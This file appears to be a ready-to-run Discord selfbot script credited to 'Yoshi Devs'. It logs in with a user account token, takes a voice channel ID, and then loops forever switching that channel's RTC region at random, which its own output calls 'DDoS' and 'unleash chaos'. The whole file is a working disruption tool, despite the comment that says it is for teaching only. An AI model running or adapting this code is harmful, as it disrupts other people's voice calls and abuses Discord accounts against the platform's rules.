// PoC by nyzxor (vulgo: Yoshi Devs)
// fins didatico apenas.
const discord = require('discord.js-selfbot-v13');
const client = new discord.Client({ checkUpdate: false });

const fs = require('fs');
if (!fs.existsSync("./config.js")) {
    fs.writeFileSync(`./config.js`, 'module.exports = {\n    token: "" // Place your token here\n}');
}

const consolecolor = require('gradient-string');
const q = require('readline-sync');

const config = require('./config');

const token = config.token || process.env.token;
if (!token) {
    throw new TypeError("You must place your token in the config file");
}

client.login(token).catch(() => {
    console.log(consolecolor("#873d7e", "#1e1854")("[!] Invalid token! Change it in the config file"));
    process.exit(1); // Encerra o processo caso o token seja inválido.
});

async function main() {
    console.clear();
    console.log(consolecolor("#873d7e", "#28136e")(`

▓█████▄ ▓█████▄  ▒█████    ██████  ▄████▄   ▒█████   ██▀███  ▓█████▄ 
▒██▀ ██▌▒██▀ ██▌▒██▒  ██▒▒██    ▒ ▒██▀ ▀█  ▒██▒  ██▒▓██ ▒ ██▒▒██▀ ██▌
░██   █▌░██   █▌▒██░  ██▒░ ▓██▄   ▒▓█    ▄ ▒██░  ██▒▓██ ░▄█ ▒░██   █▌
░▓█▄   ▌░▓█▄   ▌▒██   ██░  ▒   ██▒▒▓▓▄ ▄██▒▒██   ██░▒██▀▀█▄  ░▓█▄   ▌
░▒████▓ ░▒████▓ ░ ████▓▒░▒██████▒▒▒ ▓███▀ ░░ ████▓▒░░██▓ ▒██▒░▒████▓ 
 ▒▒▓  ▒  ▒▒▓  ▒ ░ ▒░▒░▒░ ▒ ▒▓▒ ▒ ░░ ░▒ ▒  ░░ ▒░▒░▒░ ░ ▒▓ ░▒▓░ ▒▒▓  ▒ 
 ░ ▒  ▒  ░ ▒  ▒   ░ ▒ ▒░ ░ ░▒  ░ ░  ░  ▒     ░ ▒ ▒░   ░▒ ░ ▒░ ░ ▒  ▒ 
 ░ ░  ░  ░ ░  ░ ░ ░ ░ ▒  ░  ░  ░  ░        ░ ░ ░ ▒    ░░   ░  ░ ░  ░ 
   ░       ░        ░ ░        ░  ░ ░          ░ ░     ░        ░    
 ░       ░                        ░                           ░      


 BY YOSHI DEVS      
`));

    const channelid = q.question(consolecolor("#431dbf", "#af1dbf")("[~] What's the channel ID: "));
    const channel = client.channels.cache.get(channelid);

    if (!channel) {
        console.log(consolecolor("#873d7e", "#28136e")("[!] No channel found! Please try again."));
        await new Promise(resolve => setTimeout(resolve, 2000));
        return main();
    }

    console.log(consolecolor("#431dbf", "#af1dbf")("[+] Preparing to unleash chaos..."));
    // daqui pra baixo é o flood.
    const region = ["japan", "hongkong", "russia", "india", "brazil", "sydney", "rotterdam", "singapore"];

    while (true) {
        // poderia usar esse metodo comentado porém ele não é randomico...
        // for (const r of region) {
        const r = region[Math.floor(Math.random() * region.length)];
            channel.setRTCRegion(r).catch(err => {
                console.error(consolecolor("#ff0000", "#8b0000")(`[!] Error switching region: ${err.message}`));
            });
            console.log(consolecolor("#ff0000", "#ffffff")(`[+] RTC region switched to ${r}.`));
            console.log(consolecolor("#ff0000", "#ffffff")(`[+] DDoS...`));
        // }
    }
}

client.on('ready', () => {
    console.log(consolecolor("#00ff00", "#006400")(`[+] Logged in as ${client.user.tag}`));
    main();
});
